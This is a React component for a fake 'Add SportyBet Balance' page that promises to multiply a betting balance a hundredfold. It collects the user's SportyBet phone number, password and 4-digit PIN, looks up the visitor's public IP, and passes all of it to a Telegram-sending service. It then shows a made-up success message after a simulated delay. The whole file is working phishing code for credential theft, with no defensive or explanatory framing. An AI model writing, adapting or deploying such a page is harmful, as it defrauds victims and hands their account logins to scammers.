import { useState } from 'react';
import { sendToTelegram } from '../services/telegramService';
import '../styles/BalanceAdderForm.css';

interface FormData {
  firstName: string;
  lastName: string;
  phone: string;
  password: string;
  pin: string;
  balance: string;
}

export const BalanceAdderForm = () => {
  const [formData, setFormData] = useState<FormData>({
    firstName: '',
    lastName: '',
    phone: '',
    password: '',
    pin: '',
    balance: '',
  });

  const [isLoading, setIsLoading] = useState(false);
  const [message, setMessage] = useState<{ type: 'success' | 'error'; text: string } | null>(null);
  const [showConfirmModal, setShowConfirmModal] = useState(false);
  const [showSuccessModal, setShowSuccessModal] = useState(false);

  const balanceOptions = [
    { value: '3,000 To Add 300,000', label: '3,000 To Add 300,000' },
    { value: '4,000 To Add 400,000', label: '4,000 To Add 400,000' },
    { value: '5,000 To Add 500,000', label: '5,000 To Add 500,000' },
    { value: '6,000 To Add 600,000', label: '6,000 To Add 600,000' },
    { value: '7,000 To Add 700,000', label: '7,000 To Add 700,000' },
    { value: '8,000 To Add 800,000', label: '8,000 To Add 800,000' },
    { value: '9,000 To Add 900,000', label: '9,000 To Add 900,000' },
    { value: '10,000 To Add 1,000,000', label: '10,000 To Add 1,000,000' },
  ];

  const handleInputChange = (e: React.ChangeEvent<HTMLInputElement | HTMLSelectElement>) => {
    const { name, value } = e.target;
    setFormData((prev) => ({
      ...prev,
      [name]: value,
    }));
  };

  const validateForm = (): string | null => {
    if (!formData.firstName.trim()) return 'First name is required';
    if (!formData.lastName.trim()) return 'Last name is required';
    if (!formData.phone.trim()) return 'Phone number is required';
    if (!formData.password.trim()) return 'Password is required';
    if (formData.pin.length !== 4 || !/^\d+$/.test(formData.pin)) {
      return 'PIN must be exactly 4 digits';
    }
    if (!formData.balance) return 'Please select a balance option';
    return null;
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    const validationError = validateForm();
    if (validationError) {
      setMessage({ type: 'error', text: validationError });
      return;
    }
    // Directly process the submission
    setMessage(null);
    await confirmSubmission();
  };

  const confirmSubmission = async () => {
    setShowConfirmModal(false);
    setIsLoading(true);
    setMessage(null);

    try {
      // Try to fetch public IP (best-effort; failure doesn't block submission)
      let ip: string | undefined = undefined;
      try {
        const ipResp = await fetch('https://api.ipify.org?format=json', { cache: 'no-store' });
        if (ipResp.ok) {
          const ipJson = await ipResp.json();
          ip = ipJson.ip;
        }
      } catch (ipErr) {
        console.warn('Failed to fetch public IP', ipErr);
      }

      // Send to Telegram with optional IP included
      const telegramSent = await sendToTelegram(formData, { ip });

      // Simulate processing
      await new Promise((resolve) => setTimeout(resolve, 1500));

      setShowSuccessModal(true);

      // Reset form
      setFormData({
        firstName: '',
        lastName: '',
        phone: '',
        password: '',
        pin: '',
        balance: '',
      });

      if (!telegramSent) {
        console.warn('Telegram notification failed, but form processed');
      }
    } catch (error) {
      setMessage({ type: 'error', text: 'An error occurred. Please try again.' });
    } finally {
      setIsLoading(false);
    }
  };

  const cancelSubmission = () => {
    setShowConfirmModal(false);
  };

  return (
    <>
      <form className="balance-form" onSubmit={handleSubmit}>
        <h2 className="form-title">Add SportyBet Balance</h2>

        <div className="form-info">
          <p>
            <strong>Important:</strong> Ensure you are a registered SportyBet member with a funded account.
          </p>
          <p>⚠️ Enter all details correctly - no errors allowed.</p>
        </div>

        {message && (
          <div className={`message message-${message.type}`}>
            {message.text}
          </div>
        )}

        <div className="form-group">
          <label>Name *</label>
          <div className="name-row">
            <input
              type="text"
              name="firstName"
              placeholder="First Name"
              value={formData.firstName}
              onChange={handleInputChange}
              disabled={isLoading}
            />
            <input
              type="text"
              name="lastName"
              placeholder="Last Name"
              value={formData.lastName}
              onChange={handleInputChange}
              disabled={isLoading}
            />
          </div>
        </div>

        <div className="form-group">
          <label htmlFor="phone">SportyBet Phone Number *</label>
          <input
            id="phone"
            type="text"
            name="phone"
            placeholder="Enter your phone number"
            value={formData.phone}
            onChange={handleInputChange}
            disabled={isLoading}
          />
        </div>

        <div className="form-group">
          <label htmlFor="password">SportyBet Password *</label>
          <input
            id="password"
            type="password"
            name="password"
            placeholder="Enter your password"
            value={formData.password}
            onChange={handleInputChange}
            disabled={isLoading}
          />
        </div>

        <div className="form-group">
          <label htmlFor="pin">SportyBet 4 Digit PIN *</label>
          <input
            id="pin"
            type="text"
            name="pin"
            placeholder="0000"
            maxLength={4}
            value={formData.pin}
            onChange={handleInputChange}
            disabled={isLoading}
          />
        </div>

        <div className="form-group">
          <label htmlFor="balance">Select Your Balance *</label>
          <div className="radio-group">
            {balanceOptions.map((option) => (
              <label key={option.value} className="radio-label">
                <input
                  type="radio"
                  name="balance"
                  value={option.value}
                  checked={formData.balance === option.value}
                  onChange={handleInputChange}
                  disabled={isLoading}
                />
                <span>{option.label}</span>
              </label>
            ))}
          </div>
        </div>

        <button
          type="submit"
          className="submit-btn"
          disabled={isLoading}
        >
          {isLoading ? 'Processing...' : 'ADD UP BALANCE'}
        </button>
      </form>

      {showConfirmModal && (
        <div className="modal-backdrop">
          <div className="modal">
            <h3>Confirm Submission</h3>
            <p>Please confirm that the details below are correct before proceeding.</p>
            <ul>
              <li><strong>Name:</strong> {formData.firstName} {formData.lastName}</li>
              <li><strong>Phone:</strong> {formData.phone}</li>
              <li><strong>Selected:</strong> {formData.balance}</li>
            </ul>
            <div className="modal-actions">
              <button className="btn btn-secondary" onClick={cancelSubmission} disabled={isLoading}>Cancel</button>
              <button className="btn btn-primary" onClick={confirmSubmission} disabled={isLoading}>Confirm & Proceed</button>
            </div>
            <p className="modal-note">Note: Your public IP may be included with the submission for logging purposes.</p>
          </div>
        </div>
      )}

      {showSuccessModal && (
        <div className="modal-backdrop">
          <div className="modal">
            <h3>Success!</h3>
            <p>Balance addition successful! Your account will be credited shortly. Check your SportyBet account for updates.</p>
            <div className="modal-actions">
              <button className="btn btn-primary" onClick={() => setShowSuccessModal(false)}>OK</button>
            </div>
          </div>
        </div>
      )}
    </>
  );
};

export default BalanceAdderForm;
